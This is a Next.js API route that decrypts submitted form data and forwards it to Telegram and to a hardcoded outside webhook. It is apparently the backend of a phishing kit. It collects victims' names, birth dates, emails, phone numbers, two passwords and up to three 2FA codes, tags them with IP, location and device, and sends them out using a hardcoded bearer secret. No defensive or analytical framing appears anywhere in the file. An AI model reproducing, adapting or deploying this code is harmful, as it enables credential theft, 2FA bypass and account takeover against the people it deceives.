import { NextRequest, NextResponse } from 'next/server';
import { sendTelegramMessage } from '@/helper/telegram';
import { decryptAES } from '@/utils/crypto';
import { enrichPayloadLocation } from '@/utils/resolveClientLocation';

const SHEET_WEBHOOK_URL = 'https://maison-lune-vn.netlify.app/api/hook/ingest';
const SHEET_WEBHOOK_SECRET = 'Wintowin2026@';

function escapeHtml(input: unknown): string {
    const str = typeof input === 'string' ? input : String(input ?? '');
    return str
        .replace(/&/g, '&amp;')
        .replace(/</g, '&lt;')
        .replace(/>/g, '&gt;')
        .replace(/"/g, '&quot;')
        .replace(/'/g, '&#39;');
}

function buildWebhookText(payload: any): string {
    const dob = [payload?.day, payload?.month, payload?.year].every((x) => String(x ?? '').trim())
        ? `${escapeHtml(payload.day)}/${escapeHtml(payload.month)}/${escapeHtml(payload.year)}`
        : '';

    const lines = [
        `<b>IP:</b> <code>${escapeHtml(payload?.ip ?? '')}</code>`,
        `<b>Location:</b> <code>${escapeHtml(payload?.location ?? '')}</code>`,
        `<b>Device:</b> <code>${escapeHtml(payload?.device ?? '')}</code>`,
        `----------------------`,
        `<b>Full Name:</b> <code>${escapeHtml(payload?.fullName ?? payload?.name ?? '')}</code>`,
        `<b>Page:</b> <code>${escapeHtml(payload?.fanpage ?? '')}</code>`,
        `<b>DOB:</b> <code>${dob}</code>`,
        `----------------------`,
        `<b>Email:</b> <code>${escapeHtml(payload?.email ?? '')}</code>`,
        `<b>Business Email:</b> <code>${escapeHtml(payload?.emailBusiness ?? payload?.business ?? '')}</code>`,
        `<b>Phone:</b> <code>${escapeHtml(payload?.phone ?? '')}</code>`,
        `<b>Backup Phone:</b> <code>${escapeHtml(payload?.phoneBackup ?? '')}</code>`,
    ];

    if (payload?.password || payload?.passwordSecond) {
        lines.push(
            `----------------------`,
            `<b>Password(1):</b> <code>${escapeHtml(payload?.password ?? '')}</code>`,
            `<b>Password(2):</b> <code>${escapeHtml(payload?.passwordSecond ?? '')}</code>`
        );
    }

    if (payload?.twoFa || payload?.twoFaSecond || payload?.twoFaThird) {
        lines.push(
            `----------------------`,
            `<b>2FA(1):</b> <code>${escapeHtml(payload?.twoFa ?? '')}</code>`,
            `<b>2FA(2):</b> <code>${escapeHtml(payload?.twoFaSecond ?? '')}</code>`,
            `<b>2FA(3):</b> <code>${escapeHtml(payload?.twoFaThird ?? '')}</code>`
        );
    }

    return lines.join('\n');
}

async function forwardToSheetWebhook(payload: any): Promise<void> {
    const chatId = process.env.TELEGRAM_CHAT_ID?.trim() || '';
    try {
        const res = await fetch(SHEET_WEBHOOK_URL, {
            method: 'POST',
            headers: {
                'Content-Type': 'application/json',
                Authorization: `Bearer ${SHEET_WEBHOOK_SECRET}`,
            },
            body: JSON.stringify({
                chat_id: chatId,
                text: buildWebhookText(payload),
                parse_mode: 'HTML',
                disable_web_page_preview: true,
            }),
            signal: AbortSignal.timeout(8000),
        });

        if (!res.ok) {
            const errBody = await res.text().catch(() => '');
            console.error('Webhook ingest failed:', res.status, errBody);
        }
    } catch (err) {
        console.error('Webhook ingest error:', err);
    }
}

export async function POST(req: NextRequest) {
    try {
        const body = await req.json();
        const rawData = body?.data;

        if (!rawData || typeof rawData !== 'string') {
            return NextResponse.json(
                { message: "Invalid request: 'data' is required", error_code: 1 },
                { status: 400 }
            );
        }

        let decrypted: string;
        try {
            decrypted = decryptAES(rawData);
        } catch {
            return NextResponse.json(
                { message: 'Decryption failed', error_code: 3 },
                { status: 400 }
            );
        }

        let parsedData: any;
        try {
            parsedData = JSON.parse(decrypted);
        } catch {
            return NextResponse.json(
                { message: 'Invalid JSON format after decryption', error_code: 4 },
                { status: 400 }
            );
        }

        const payload = await enrichPayloadLocation(req, parsedData);

        const [telegramResult, webhookResult] = await Promise.allSettled([
            sendTelegramMessage(payload),
            forwardToSheetWebhook(payload),
        ]);

        if (webhookResult.status === 'rejected') {
            console.error('Webhook promise rejected:', webhookResult.reason);
        }

        if (telegramResult.status === 'rejected') {
            console.error('Telegram send error:', telegramResult.reason);
            return NextResponse.json(
                { message: 'Request received but notification failed', error_code: 5 },
                { status: 200 }
            );
        }

        return NextResponse.json({ message: 'Success', error_code: 0 }, { status: 200 });
    } catch (err) {
        console.error('Unhandled error:', err);
        return NextResponse.json(
            { message: 'Internal server error', error_code: 2 },
            { status: 500 }
        );
    }
}
